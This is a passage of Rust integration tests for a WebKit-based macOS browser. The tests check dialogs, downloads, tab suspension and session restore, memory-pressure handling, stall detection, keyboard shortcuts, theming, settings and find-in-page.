        selector: "#confirm".into(),
        modifiers: None,
    });
    title_is(&mut app, "confirm:true");
    app.call(Command::ClickPage {
        selector: "#prompt".into(),
        modifiers: None,
    });
    title_is(&mut app, "prompt:typed");
    app.call(policy(false, None, vec![], None));
    app.call(Command::ClickPage {
        selector: "#confirm".into(),
        modifiers: None,
    });
    title_is(&mut app, "confirm:false");
    app.call(Command::ClickPage {
        selector: "#prompt".into(),
        modifiers: None,
    });
    title_is(&mut app, "prompt:null");
    let log = app.call(Command::Log);
    assert!(
        log.as_array()
            .unwrap()
            .iter()
            .any(|e| e == "dialog:confirm:sure?"),
        "{log}"
    );
    app.quit();
}

/// IT-108: the file chooser receives the policy's files (name + size checked in the page).
#[test]
#[ignore]
fn it108_file_chooser() {
    let fx = Fixtures::start();
    let dir = tempfile::tempdir().unwrap();
    let a = dir.path().join("a.txt");
    let b = dir.path().join("b.bin");
    std::fs::write(&a, b"hello").unwrap();
    std::fs::write(&b, vec![7u8; 1234]).unwrap();
    let mut app = App::launch(&[&fx.url("/upload")]);
    app.wait(None, "finished", 0);
    let files = vec![
        a.to_string_lossy().into_owned(),
        b.to_string_lossy().into_owned(),
    ];
    app.call(policy(true, None, files, None));
    app.call(Command::ClickPage {
        selector: "#file".into(),
        modifiers: None,
    });
    title_is(&mut app, "files:a.txt=5,b.bin=1234");
    app.quit();
}

/// IT-109: an attachment downloads to the downloads directory with identical contents.
#[test]
#[ignore]
fn it109_download() {
    let fx = Fixtures::start();
    let downloads = tempfile::tempdir().unwrap();
    let mut app = App::launch(&[&fx.url("/page?title=Start")]);
    app.wait(None, "finished", 0);
    app.call(policy(
        false,
        None,
        vec![],
        Some(downloads.path().to_string_lossy().into_owned()),
    ));
    app.call(Command::Navigate {
        text: fx.url("/download"),
    });
    let target = downloads.path().join("fixture.bin");
    let start = Instant::now();
    loop {
        let log = app.call(Command::Log);
        if log.as_array().unwrap().iter().any(|e| {
            e.as_str()
                .is_some_and(|e| e.starts_with("download_finished:"))
        }) {
            break;
        }
        assert!(
            start.elapsed() < Duration::from_secs(10),
            "download did not finish; log: {log}"
        );
        std::thread::sleep(Duration::from_millis(50));
    }
    assert_eq!(
        std::fs::read(&target).unwrap(),
        pw_stress::fixtures::download_body()
    );
    // The page that started the download stays put.
    assert_eq!(app.active_tab()["title"], "Start");
    // A second download of the same name gets a unique name.
    app.call(Command::Navigate {
        text: fx.url("/download"),
    });
    app.until("second download", |_| {
        downloads.path().join("fixture (1).bin").exists()
    });
    app.quit();
}

/// External-scheme links never navigate the page; with the policy refusing them they're only logged.
#[test]
#[ignore]
fn it_external_links_are_not_followed() {
    let fx = Fixtures::start();
    let mut app = App::launch(&[&fx.url("/external")]);
    app.wait(None, "finished", 0);
    app.call(policy(false, None, vec![], None));
    app.call(Command::ClickPage {
        selector: "#mail".into(),
        modifiers: None,
    });
    let start = Instant::now();
    loop {
        let log = app.call(Command::Log);
        if log
            .as_array()
            .unwrap()
            .iter()
            .any(|e| e == "external_url:mailto:someone@example.com")
        {
            break;
        }
        assert!(start.elapsed() < Duration::from_secs(5), "{log}");
        std::thread::sleep(Duration::from_millis(30));
    }
    assert_eq!(app.active_tab()["url"], fx.url("/external"));
    app.quit();
}

/// IT-112: suspend → restore keeps URL, back/forward list, and scroll (±50 px on a deterministic page).
#[test]
#[ignore]
fn it112_suspend_restore() {
    let fx = Fixtures::start();
    let mut app = launch_with_page(&fx, "First");
    let s = app.seq();
    app.call(Command::Navigate {
        text: fx.url("/tall"),
    });
    app.wait(None, "finished", s);
    app.eval("window.scrollTo(0, 1500); String(window.scrollY)");
    // WebKit records the scroll position into the history item asynchronously.
    std::thread::sleep(Duration::from_millis(500));
    let tall = tab_id(&app.active_tab());
    let other = app.call(Command::OpenTab {
        url: None,
        owner: None,
        background: None,
    })["tab"]
        .as_u64()
        .unwrap();
    app.call(Command::Suspend { tab: tall });
    let t = app.tabs().into_iter().find(|t| tab_id(t) == tall).unwrap();
    assert_eq!(t["suspended"], true);
    assert_eq!(t["live"], false);
    assert_eq!(t["url"], fx.url("/tall"), "URL kept while suspended");

    let s = app.seq();
    app.call(Command::SelectTab { tab: tall });
    // The restored page loads again (it may come from the profile's HTTP cache, shared by all its pages).
    app.wait(Some(tall), "finished", s);
    let t = app.active_tab();
    assert_eq!(t["url"], fx.url("/tall"));
    assert_eq!(t["can_go_back"], true, "back list restored");
    let start = Instant::now();
    loop {
        let y: f64 = app.eval("String(window.scrollY)").parse().unwrap_or(0.0);
        if (y - 1500.0).abs() <= 50.0 {
            break;
        }
        assert!(start.elapsed() < Duration::from_secs(3), "scrollY {y}");
        std::thread::sleep(Duration::from_millis(50));
    }
    // The active tab can't be suspended.
    assert!(app.try_call(Command::Suspend { tab: tall }).is_err());
    let _ = other;
    app.quit();
}

/// IT-113: memory pressure and the user's tabs: a warning puts none to sleep (the memory saver only offers tabs left
/// alone long enough, and these were just opened); critical puts every background one to sleep, never the active
/// one, and the bar says so.
#[test]
#[ignore]
fn it113_memory_pressure() {
    let fx = Fixtures::start();
    let mut app = launch_with_page(&fx, "T0");
    for i in 1..=4 {
        let id = app.call(Command::OpenTab {
            url: Some(fx.url(&format!("/page?title=T{i}"))),
            owner: None,
            background: None,
        })["tab"]
            .as_u64()
            .unwrap();
        app.wait(Some(id), "finished", 0);
    }
    let active = tab_id(&app.active_tab());
    let r = app.call(Command::SimulateMemoryPressure {
        level: "warn".into(),
    });
    assert_eq!(r["suspended"], 0, "a warning takes none of the user's tabs");
    assert!(app.state()["windows"][0]["memory_bar"].is_null());
    let r = app.call(Command::SimulateMemoryPressure {
        level: "critical".into(),
    });
    assert_eq!(r["suspended"], 4);
    let tabs = app.tabs();
    for t in &tabs {
        assert_eq!(t["suspended"] == true, tab_id(t) != active, "{t}");
    }
    let bar = app.state()["windows"][0]["memory_bar"].clone();
    assert!(
        bar.as_str()
            .is_some_and(|b| b.contains("4 tabs were put to sleep")),
        "{bar}"
    );
    app.call(Command::Click {
        control: "memory_later".into(),
    });
    assert!(app.state()["windows"][0]["memory_bar"].is_null());
    app.quit();
}

fn titles(app: &mut App) -> Vec<String> {
    app.tabs()
        .iter()
        .map(|t| t["title"].as_str().unwrap_or_default().to_string())
        .collect()
}

fn session_restore(kill: bool) {
    let fx = Fixtures::start();
    let mut app = launch_with_page(&fx, "S1");
    for t in ["S2", "S3"] {
        let id = app.call(Command::OpenTab {
            url: Some(fx.url(&format!("/page?title={t}"))),
            owner: None,
            background: None,
        })["tab"]
            .as_u64()
            .unwrap();
        app.wait(Some(id), "finished", 0);
    }
    // Agent tabs are not part of the saved session.
    app.call(Command::OpenTab {
        url: Some(fx.url("/page?title=Agent")),
        owner: Some("agent:x".into()),
        background: Some(true),
    });
    let s2 = app.tabs()[1]["id"].as_u64().unwrap();
    app.call(Command::SelectTab { tab: s2 });
    app.until("titles", |s| {
        s["windows"][0]["tabs"]
            .as_array()
            .unwrap()
            .iter()
            .filter(|t| t["title"] != "")
            .count()
            >= 3
    });
    // Snapshots are written every second.
    std::thread::sleep(Duration::from_millis(2500));
    let profile = if kill {
        app.kill_keep_profile()
    } else {
        app.quit_keep_profile()
    };

    let before = fx.requests().len();
    let mut app = App::launch_in(profile, &[]);
    app.wait(None, "finished", 0);
    assert_eq!(titles(&mut app), ["S1", "S2", "S3"]);
    let active = app.active_tab();
    assert_eq!(active["title"], "S2");
    let tabs = app.tabs();
    assert_eq!(
        tabs.iter().filter(|t| t["suspended"] == true).count(),
        2,
        "background tabs restore lazily"
    );
    std::thread::sleep(Duration::from_millis(500));
    let fetched: Vec<String> = fx.requests()[before..]
        .iter()
        .filter(|p| p.starts_with("/page"))
        .cloned()
        .collect();
    // The active tab may be served from WebKit's disk cache; background tabs must not load at all (G1-05).
    assert!(
        fetched.iter().all(|p| p == "/page?title=S2"),
        "only the active tab may hit the network: {fetched:?}"
    );
    app.quit();
}

/// IT-114: session restore after a clean quit.
#[test]
#[ignore]
fn it114_session_restore_after_quit() {
    session_restore(false);
}

/// IT-114: session restore after `kill -9`.
#[test]
#[ignore]
fn it114_session_restore_after_kill() {
    session_restore(true);
}

/// IT-120: a corrupt or future-version session file is backed up and the app starts empty, without crashing.
#[test]
#[ignore]
fn it120_corrupt_session_file() {
    for content in [
        &b"{\"version\":1,\"windows\":[{\"act"[..],
        br#"{"version":42,"windows":[]}"#,
    ] {
        let profile = tempfile::tempdir().unwrap();
        std::fs::write(profile.path().join("session.json"), content).unwrap();
        let mut app = App::launch_in(profile, &[]);
        let tabs = app.tabs();
        assert_eq!(tabs.len(), 1);
        assert_eq!(tabs[0]["overlay"], "new_tab");
        let backups = std::fs::read_dir(app.profile())
            .unwrap()
            .filter(|e| {
                e.as_ref()
                    .unwrap()
                    .file_name()
                    .to_string_lossy()
                    .starts_with("session.corrupt-")
            })
            .count();
        assert_eq!(backups, 1);
        app.quit();
    }
}

/// Watchdog self-test (1.8 "done when"): a deliberate 300 ms block is counted as one > 250 ms stall. A longer one
/// (1.2 s, past the five samples) is caught in the act: the main thread's stack names what blocks it (the hook's
/// sleep), not the run loop's idle wait, as a tool started after the stall would see it, and the report gives the
/// stall's whole length.
#[test]
#[ignore]
fn it_watchdog_self_test() {
    let mut app = App::launch(&[]);
    app.call(Command::ResetStalls);
    app.call(Command::StallMain { ms: 300 });
    std::thread::sleep(Duration::from_millis(100));
    let m = app.call(Command::Metrics);
    let stalls = &m["stalls"];
    assert!(stalls["over_250"].as_u64().unwrap() >= 1, "{m}");
    let max = stalls["max_ms"].as_u64().unwrap();
    assert!((300..400).contains(&max), "max {max}");
    app.call(Command::ResetStalls);
    app.call(Command::StallMain { ms: 1200 });
    let start = Instant::now();
    let mut stack = Value::Null;
    while stack.is_null() && start.elapsed() < Duration::from_secs(3) {
        std::thread::sleep(Duration::from_millis(100));
        stack = app.call(Command::Metrics)["stalls"]["last_stack"].clone();
    }
    let frames: Vec<&str> = stack
        .as_array()
        .unwrap_or_else(|| panic!("no stack for the stall"))
        .iter()
        .filter_map(Value::as_str)
        .collect();
    let joined = frames.join("\n");
    eprintln!("watchdog: the stalled main thread\n{joined}");
    assert!(
        frames.iter().any(|f| f.contains("hooks")) && frames.iter().any(|f| f.contains("sleep")),
        "{joined}"
    );
    assert!(!frames[0].contains("mach_msg"), "{joined}");
    let logs = app.profile().join("logs");
    // The newest report (the 300 ms stall has one too; their names carry the time).
    let mut reports: Vec<_> = std::fs::read_dir(&logs)
        .unwrap()
        .flatten()
        .map(|e| e.path())
        .filter(|p| {
            p.file_name()
                .is_some_and(|n| n.to_string_lossy().starts_with("stall-"))
        })
        .collect();
    reports.sort();
    let report = reports
        .last()
        .map(|p| std::fs::read_to_string(p).unwrap())
        .unwrap_or_else(|| panic!("no stall report in {}", logs.display()));
    let ms: u64 = report
        .split("stalled ")
        .nth(1)
        .and_then(|r| r.split(" ms").next())
        .and_then(|n| n.parse().ok())
        .unwrap_or_else(|| panic!("{report}"));
    assert!((1100..2000).contains(&ms), "the stall's length: {report}");
    app.quit();
}

/// Metrics attribute our WebKit processes: one WebContent per live tab plus Networking and GPU.
#[test]
#[ignore]
fn it_metrics_attribution() {
    let fx = Fixtures::start();
    let mut app = launch_with_page(&fx, "M1");
    let id = app.call(Command::OpenTab {
        url: Some(fx.url("/page?title=M2")),
        owner: None,
        background: None,
    })["tab"]
        .as_u64()
        .unwrap();
    app.wait(Some(id), "finished", 0);
    let m = app.call(Command::Metrics);
    let procs = m["webkit"].as_array().unwrap();
    let count = |k: &str| {
        procs
            .iter()
            .filter(|p| p["kind"].as_str().unwrap_or("").starts_with(k))
            .count()
    };
    assert_eq!(count("WebContent"), 2, "{m}");
    assert!(count("Networking") >= 1 && count("GPU") >= 1, "{m}");
    assert!(m["total"].as_u64().unwrap() > m["ui"].as_u64().unwrap());
    eprintln!(
        "metrics: ui={} MB total={} MB",
        m["ui"].as_u64().unwrap() >> 20,
        m["total"].as_u64().unwrap() >> 20
    );
    app.quit();
}

/// IT-118: opening 100 tabs never stalls the main thread > 250 ms; every tab is in the model.
#[test]
#[ignore]
fn it118_hundred_tabs() {
    let fx = Fixtures::start();
    let mut app = launch_with_page(&fx, "T0");
    app.call(Command::ResetStalls);
    for i in 1..100 {
        app.call(Command::OpenTab {
            url: Some(fx.url(&format!("/page?title=T{i}"))),
            owner: None,
            background: Some(true),
        });
        if i % 20 == 0 {
            // Keep the 8 GB reference machine out of swap: suspend everything in the background.
            app.call(Command::SimulateMemoryPressure {
                level: "critical".into(),
            });
        }
    }
    assert_eq!(app.tabs().len(), 100);
    let m = app.call(Command::Metrics);
    assert_eq!(m["stalls"]["over_250"], 0, "{}", m["stalls"]);
    eprintln!("IT-118 stalls: {}", m["stalls"]);
    app.quit();
}

/// IT-107 (UI): without a policy, dialogs show in the tab's content panel and the real buttons answer them;
/// a background tab's dialog waits until that tab is selected.
#[test]
#[ignore]
fn it107_dialog_panel_buttons() {
    let fx = Fixtures::start();
    let mut app = App::launch(&[&fx.url("/dialogs")]);
    app.wait(None, "finished", 0);
    let dialogs = tab_id(&app.active_tab());
    app.call(Command::ClickPage {
        selector: "#confirm".into(),
        modifiers: None,
    });
    app.until("pending dialog", |s| {
        s["windows"][0]["tabs"][0]["pending"] == 1
    });
    app.call(Command::Click {
        control: "dialog_ok".into(),
    });
    title_is(&mut app, "confirm:true");

    // Queue a dialog, switch away before it fires: it must wait for its tab.
    app.call(Command::ClickPage {
        selector: "#later".into(),
        modifiers: None,
    });
    let other = app.call(Command::OpenTab {
        url: Some(fx.url("/page?title=Other")),
        owner: None,
        background: None,
    })["tab"]
        .as_u64()
        .unwrap();
    app.wait(Some(other), "finished", 0);
    app.until("background dialog queued", move |s| {
        s["windows"][0]["tabs"]
            .as_array()
            .unwrap()
            .iter()
            .any(|t| t["id"] == dialogs && t["pending"] == 1)
    });
    assert!(
        app.try_call(Command::Click {
            control: "dialog_ok".into()
        })
        .is_ok(),
        "button exists"
    );
    // Clicking OK on the other (active) tab answers nothing.
    let still = app
        .tabs()
        .into_iter()
        .find(|t| tab_id(t) == dialogs)
        .unwrap();
    assert_eq!(still["pending"], 1);
    app.call(Command::SelectTab { tab: dialogs });
    app.call(Command::Click {
        control: "dialog_cancel".into(),
    });
    title_is(&mut app, "later:false");
    app.quit();
}

/// IT-122: bookmarks added with the real star button survive a relaunch; a corrupt bookmarks file never crashes.
#[test]
#[ignore]
fn it122_bookmarks_persist() {
    let fx = Fixtures::start();
    let mut app = launch_with_page(&fx, "Saved");
    app.until("title", |s| s["windows"][0]["tabs"][0]["title"] == "Saved");
    app.call(Command::Click {
        control: "bookmark_star".into(),
    });
    let url = fx.url("/page?title=Saved");
    let u = url.clone();
    app.until("bookmarked", move |s| {
        s["bookmarks"]
            .as_array()
            .is_some_and(|b| b.iter().any(|x| x == u.as_str()))
    });
    std::thread::sleep(Duration::from_millis(300));
    let profile = app.quit_keep_profile();
    let mut app = App::launch_in(profile, &[]);
    assert_eq!(app.state()["bookmarks"][0], url.as_str());
    // Toggling again removes it.
    app.wait(None, "finished", 0);
    app.call(Command::Click {
        control: "bookmark_star".into(),
    });
    app.until("unbookmarked", |s| {
        s["bookmarks"].as_array().is_some_and(|b| b.is_empty())
    });
    let profile = app.quit_keep_profile();

    std::fs::write(profile.path().join("bookmarks.json"), b"{broken").unwrap();
    let mut app = App::launch_in(profile, &[]);
    assert_eq!(app.state()["bookmarks"].as_array().unwrap().len(), 0);
    app.quit();
}

fn key(app: &mut App, key: &str, modifiers: &str) {
    // Key equivalents reach only an active app; activation is asynchronous, so a first key press can arrive
    // before it completes. A harmless Escape activates the app; wait for that before the real key.
    if app.state()["app_active"] != true {
        app.call(Command::Key {
            key: "\u{1b}".into(),
            modifiers: String::new(),
            key_code: Some(53),
        });
        app.until("app active", |s| s["app_active"] == true);
    }
    app.call(Command::Key {
        key: key.into(),
        modifiers: modifiers.into(),
        key_code: None,
    });
    std::thread::sleep(Duration::from_millis(150));
}

/// IT-104 (keyboard): ⌘T, ⌘W, ⌘⇧T, ⌘1/⌘9, ⌃Tab / ⌃⇧Tab, ⌘⇧[ / ⌘⇧] through real key events.
#[test]
#[ignore]
fn it104_keyboard_shortcuts() {
    let fx = Fixtures::start();
    let mut app = launch_with_page(&fx, "K1");
    // The first key activates the app (asynchronously); give activation a moment before real shortcuts.
    key(&mut app, "\u{1b}", "");
    std::thread::sleep(Duration::from_millis(500));
    key(&mut app, "t", "cmd");
    key(&mut app, "t", "cmd");
    assert_eq!(app.tabs().len(), 3, "⌘T");
    let ids: Vec<u64> = app.tabs().iter().map(tab_id).collect();
    key(&mut app, "1", "cmd");
    assert_eq!(tab_id(&app.active_tab()), ids[0], "⌘1");
    key(&mut app, "9", "cmd");
    assert_eq!(tab_id(&app.active_tab()), ids[2], "⌘9 = last tab");
    key(&mut app, "\t", "ctrl");
    assert_eq!(tab_id(&app.active_tab()), ids[0], "⌃Tab wraps");
    key(&mut app, "\t", "ctrl+shift");
    assert_eq!(tab_id(&app.active_tab()), ids[2], "⌃⇧Tab");
    key(&mut app, "{", "cmd+shift");
    assert_eq!(tab_id(&app.active_tab()), ids[1], "⌘⇧[");
    key(&mut app, "}", "cmd+shift");
    assert_eq!(tab_id(&app.active_tab()), ids[2], "⌘⇧]");
    key(&mut app, "1", "cmd");
    key(&mut app, "w", "cmd");
    assert_eq!(app.tabs().len(), 2, "⌘W");
    key(&mut app, "T", "cmd+shift");
    let t = app.until("reopened", |s| {
        s["windows"][0]["tabs"]
            .as_array()
            .unwrap()
            .iter()
            .any(|t| t["title"] == "K1")
    });
    assert_eq!(t["windows"][0]["tabs"].as_array().unwrap().len(), 3, "⌘⇧T");
    app.quit();
}

/// Downloads show a toolbar indicator after the first download in the app session.
#[test]
#[ignore]
fn it109_download_indicator() {
    let fx = Fixtures::start();
    let downloads = tempfile::tempdir().unwrap();
    let mut app = launch_with_page(&fx, "Start");
    assert_eq!(app.state()["windows"][0]["downloads_indicator"], false);
    app.call(policy(
        false,
        None,
        vec![],
        Some(downloads.path().to_string_lossy().into_owned()),
    ));
    app.call(Command::Navigate {
        text: fx.url("/download"),
    });
    let s = app.until("download finished", |s| s["downloads"]["last"].is_string());
    assert_eq!(s["downloads"]["active"], 0);
    let s = app.until("indicator", |s| {
        s["windows"][0]["downloads_indicator"] == true
    });
    assert!(
        s["downloads"]["last"]
            .as_str()
            .unwrap()
            .ends_with("fixture.bin")
    );
    app.quit();
}

/// IT-312: the page menu's "Download Image" downloads the image (WebKit hands the download to the UI delegate's
/// private `contextMenuDidCreateDownload`, which nothing took before): the file lands, the downloads button shows, and
/// the downloads panel shows the image's thumbnail.
#[test]
#[ignore]
fn it312_download_image_from_the_page_menu() {
    let fx = Fixtures::start();
    let downloads = tempfile::tempdir().unwrap();
    let mut app = launch_with_page(&fx, "Start");
    app.call(policy(
        false,
        None,
        vec![],
        Some(downloads.path().to_string_lossy().into_owned()),
    ));
    let s = app.seq();
    app.call(Command::Navigate {
        text: fx.url("/image"),
    });
    app.wait(None, "finished", s);
    let at = app.call(Command::Eval {
        tab: None,
        js: "(() => { const r = document.getElementById('swatch').getBoundingClientRect(); return JSON.stringify([r.x + r.width / 2, r.y + r.height / 2]); })()".into(),
    });
    let at: Vec<f64> = serde_json::from_str(at.as_str().unwrap()).unwrap();
    app.call(Command::PageMenu {
        x: at[0],
        y: at[1],
        title: "Download Image".into(),
    });
    let st = app.until("the image downloaded", |s| {
        s["downloads"]["last"].is_string()
    });
    let last = st["downloads"]["last"].as_str().unwrap().to_string();
    assert!(last.ends_with(".png"), "{last}");
    assert!(
        std::fs::read(&last).unwrap().starts_with(b"\x89PNG"),
        "{last} is the image"
    );
    app.until("the downloads button", |s| {
        s["windows"][0]["downloads_indicator"] == true
    });
    // The panel shows the image's thumbnail (made at most 72 px; the 4 px image stays 4 px: 2 pt).
    app.call(Command::DownloadsPanel {
        action: "open".into(),
    });
    let start = Instant::now();
    loop {
        let p = app.call(Command::DownloadsPanel {
            action: "state".into(),
        });
        if p["rows"][0]["thumbnail"] == serde_json::json!([2.0, 2.0]) {
            break;
        }
        assert!(
            start.elapsed() < Duration::from_secs(5),
            "no thumbnail: {p}"
        );
        std::thread::sleep(Duration::from_millis(50));
    }
    app.quit();
}

/// IT-313: a tab playing sound shows a speaker; muted, the speaker is crossed out; unmuted, it plays again. (A click
/// on the speaker mutes too: the tab row takes no click in a window that isn't key, which background mode never has,
/// so that was probed by hand in a key window.)
#[test]
#[ignore]
fn it313_tab_speaker() {
    let fx = Fixtures::start();
    let mut app = launch_with_page(&fx, "Start");
    let s = app.seq();
    app.call(Command::Navigate {
        text: fx.url("/sound"),
    });
    app.wait(None, "finished", s);
    // Both, in either order: WebKit's playing state can come before the page's `play()` promise sets the title.
    let st = app.until("the speaker, and the page playing", |s| {
        s["windows"][0]["tabs"][0]["sound"]["kind"] == "playing"
            && s["windows"][0]["tabs"][0]["title"] == "Sound playing"
    });
    let tab = st["windows"][0]["tabs"][0]["id"].as_u64().unwrap();
    app.call(Command::TabMenu {
        tab,
        title: "Mute Site".into(),
    });
    app.until("muted, crossed out", |s| {
        let t = &s["windows"][0]["tabs"][0];
        t["muted"] == true && t["sound"]["kind"] == "muted"
    });
    app.call(Command::TabMenu {
        tab,
        title: "Unmute Site".into(),
    });
    app.until("unmuted, playing again", |s| {
        let t = &s["windows"][0]["tabs"][0];
        t["muted"] == false && t["sound"]["kind"] == "playing"
    });
    app.quit();
}

/// IT-314: the downloads button tells what downloads do. While one runs, a ring shows its progress; when it is done,
/// the button turns to the accent color until the user opens the panel.
#[test]
#[ignore]
fn it314_downloads_button_shows_progress() {
    let fx = Fixtures::start();
    let downloads = tempfile::tempdir().unwrap();
    let mut app = launch_with_page(&fx, "Start");
    app.call(policy(
        false,
        None,
        vec![],
        Some(downloads.path().to_string_lossy().into_owned()),
    ));
    app.call(Command::Navigate {
        text: fx.url("/slow-download?size=1048576&ms=60"),
    });
    let st = app.until("a ring with progress", |s| {
        let b = &s["windows"][0]["downloads_badge"];
        b["ring"] == true && b["fraction"].as_f64().is_some_and(|f| f > 0.0 && f < 1.0)
    });
    assert!(st["windows"][0]["downloads_badge"]["tint"].is_null());
    app.until("done: the accent color, no ring", |s| {
        let b = &s["windows"][0]["downloads_badge"];
        b["ring"] == false && b["tint"] == "accent"
    });
    app.call(Command::DownloadsPanel {
        action: "open".into(),
    });
    app.until("seen: the plain button again", |s| {
        let b = &s["windows"][0]["downloads_badge"];
        b["ring"] == false && b["tint"].is_null()
    });
    app.quit();
}

/// IT-315: the theme. A forced appearance reaches the user's pages (`prefers-color-scheme`) but not an
/// agent's, parked or shown; the accent and the frame's tint take effect; the choice is remembered across launches;
/// System removes the override.
#[test]
#[ignore]
fn it315_theme() {
    let fx = Fixtures::start();
    let mut app = launch_with_page(&fx, "User");
    let user = tab_id(&app.active_tab());
    let agent = app.call(Command::OpenTab {
        url: Some(fx.url("/page?title=Agent")),
        owner: Some("agent:helper".into()),
        background: Some(true),
    })["tab"]
        .as_u64()
        .unwrap();
    app.wait(Some(agent), "finished", 0);
    let scheme = |app: &mut App, tab: u64| {
        app.call(Command::Eval {
            tab: Some(tab),
            js: "matchMedia('(prefers-color-scheme: dark)').matches ? 'dark' : 'light'".into(),
        })
        .as_str()
        .unwrap()
        .to_string()
    };
    let system = scheme(&mut app, user);
    assert_eq!(scheme(&mut app, agent), system);
    assert!(app.state()["theme"]["app"].is_null(), "System: no override");
    let forced = if system == "dark" { "light" } else { "dark" };
    let theme =
        |app: &mut App, appearance: Option<&str>, accent: Option<&str>, tint: Option<&str>| {
            app.call(Command::Theme {
                appearance: appearance.map(Into::into),
                accent: accent.map(Into::into),
                tint: tint.map(Into::into),
            });
        };

    theme(&mut app, Some(forced), None, None);
    let start = Instant::now();
    while scheme(&mut app, user) != forced {
        assert!(
            start.elapsed() < Duration::from_secs(5),
            "the user's page follows the theme"
        );
        std::thread::sleep(Duration::from_millis(50));
    }
    assert_eq!(
        scheme(&mut app, agent),
        system,
        "an agent's page keeps the system's (parked)"
    );
    app.call(Command::SelectTab { tab: agent });
    std::thread::sleep(Duration::from_millis(300));
    assert_eq!(
        scheme(&mut app, agent),
        system,
        "an agent's page keeps the system's (shown)"
    );
    app.call(Command::SelectTab { tab: user });

    theme(&mut app, None, Some("green"), Some("orange"));
    let st = app.state();
    assert_eq!(
        (&st["theme"]["accent"], &st["theme"]["tint"]),
        (&"green".into(), &"orange".into())
    );
    assert_eq!(st["windows"][0]["tinted"], true);
    theme(&mut app, None, None, Some("none"));
    assert_eq!(
        app.state()["windows"][0]["tinted"],
        false,
        "no tint: no layer"
    );
    theme(&mut app, None, None, Some("pink"));

    // Remembered across launches, and in force before the first window.
    let profile = app.quit_keep_profile();
    let settings = std::fs::read_to_string(profile.path().join("settings.json")).unwrap();
    assert!(
        settings.contains(&format!("\"{forced}\"")) && settings.contains("\"pink\""),
        "{settings}"
    );
    let mut app = App::launch_in(profile, &[]);
    let st = app.state();
    assert_eq!(st["theme"]["appearance"], forced);
    assert_eq!(st["theme"]["accent"], "green");
    assert_eq!(st["windows"][0]["tinted"], true);
    assert!(
        st["theme"]["app"].is_string(),
        "overridden: {}",
        st["theme"]
    );

    theme(&mut app, Some("system"), Some("none"), Some("none"));
    let st = app.state();
    assert!(st["theme"]["app"].is_null(), "System again: no override");
    assert_eq!(st["windows"][0]["tinted"], false);
    app.quit();
}

/// IT-316: the settings window. Built when first opened, its swatches set the theme, its controls follow changes made
/// elsewhere (the View menu's tab layout), and it opens again showing the settings as they are.
#[test]
#[ignore]
fn it316_settings_window() {
    let fx = Fixtures::start();
    let mut app = launch_with_page(&fx, "Start");
    let settings = |app: &mut App, action: &str| {
        app.call(Command::SettingsWindow {
            action: action.into(),
        })
    };
    assert_eq!(
        settings(&mut app, "state")["open"],
        false,
        "built only when opened"
    );
    settings(&mut app, "open");
    let st = settings(&mut app, "state");
    assert_eq!((&st["open"], &st["appearance"]), (&true.into(), &0.into()));
    assert_eq!(st["collapse_enabled"], false, "collapsing needs side tabs");

    settings(&mut app, "pick:accent:orange");
    settings(&mut app, "pick:tint:graphite");
    let theme = app.state()["theme"].clone();
    assert_eq!(
        (&theme["accent"], &theme["tint"]),
        (&"orange".into(), &"graphite".into())
    );
    assert_eq!(app.state()["windows"][0]["tinted"], true);
    settings(&mut app, "pick:tint:none");
    assert!(app.state()["theme"]["tint"].is_null());

    // The frame takes no color from behind the window unless the user chose a translucent frame: its own
    // color under the chrome by default, in every window, new ones too; kept in the settings.
    assert_eq!(settings(&mut app, "state")["translucent"], false);
    assert_eq!(app.state()["windows"][0]["solid"], true, "by default");
    settings(&mut app, "pick:translucent:on");
    assert_eq!(settings(&mut app, "state")["translucent"], true);
    assert_eq!(app.state()["windows"][0]["solid"], false);
    settings(&mut app, "pick:tint:pink");
    assert_eq!(
        app.state()["windows"][0]["tinted"],
        true,
        "a tint goes over either"
    );
    settings(&mut app, "pick:translucent:off");
    let st = app.state();
    assert_eq!(
        (&st["windows"][0]["solid"], &st["windows"][0]["tinted"]),
        (&true.into(), &true.into())
    );
    settings(&mut app, "pick:tint:none");

    // A change made elsewhere shows in the window.
    app.call(Command::TabLayout {
        layout: "left".into(),
        collapsed: None,
    });
    let st = settings(&mut app, "state");
    assert_eq!(
        (&st["tabs"], &st["collapse_enabled"]),
        (&1.into(), &true.into())
    );
    app.call(Command::Theme {
        appearance: Some("dark".into()),
        accent: None,
        tint: None,
    });
    assert_eq!(settings(&mut app, "state")["appearance"], 2);

    settings(&mut app, "close");
    assert_eq!(settings(&mut app, "state")["open"], false, "closed");
    // Opened again: the same window, showing the settings as they are now.
    settings(&mut app, "open");
    let st = settings(&mut app, "state");
    assert_eq!(
        (&st["open"], &st["appearance"], &st["tabs"]),
        (&true.into(), &2.into(), &1.into())
    );
    app.quit();
}

/// IT-317: find in page. ⌘F opens the bar; what is typed is searched with a match count; next
/// and previous move through the matches; a word that isn't there says so; ⌘E takes the selection; another tab
/// closes the bar.
#[test]
#[ignore]
fn it317_find_in_page() {
    let fx = Fixtures::start();
    let mut app = launch_with_page(&fx, "Start");
    app.call(Command::Eval {
        tab: None,
        js: "document.body.innerHTML = '<p>apple banana</p><p>Apple cherry</p><p>an apple pie</p>'; 'ok'".into(),
    });
    let find = |app: &mut App, action: &str| {
        app.call(Command::Find {
            action: action.into(),
        });
    };
    let count_is = |app: &mut App, what: &str, want: &str| {
        app.until(what, |s| s["windows"][0]["find"]["count"] == want);
    };
    assert_eq!(app.state()["windows"][0]["find"]["open"], false);
    find(&mut app, "open");
    assert_eq!(app.state()["windows"][0]["find"]["open"], true);
    find(&mut app, "type:apple");
    count_is(&mut app, "three matches, the first", "1 of 3");
    find(&mut app, "next");
    count_is(&mut app, "the second", "2 of 3");
    find(&mut app, "previous");
    count_is(&mut app, "back to the first", "1 of 3");
    find(&mut app, "type:zzqqxx");
    count_is(&mut app, "none", "No results");
    find(&mut app, "close");
    assert_eq!(app.state()["windows"][0]["find"]["open"], false);

    // ⌘E: the selection; ⌘G then searches it (and opens the bar).
    app.call(Command::Eval {
        tab: None,
        js: "(() => { const r = document.createRange(); const t = document.querySelector('p').firstChild; r.setStart(t, 6); r.setEnd(t, 12); getSelection().removeAllRanges(); getSelection().addRange(r); return getSelection().toString() })()".into(),
    });
    find(&mut app, "selection");
    app.until("the selection is the search", |s| {
        s["windows"][0]["find"]["text"] == "banana"
    });
    find(&mut app, "next");
    count_is(&mut app, "banana once", "1 of 1");

    // Another tab closes the bar.
    app.call(Command::OpenTab {
        url: Some(fx.url("/page?title=Other")),
        owner: None,
        background: None,
    });
    app.until("closed on another tab", |s| {
        s["windows"][0]["find"]["open"] == false
    });
    app.quit();
}

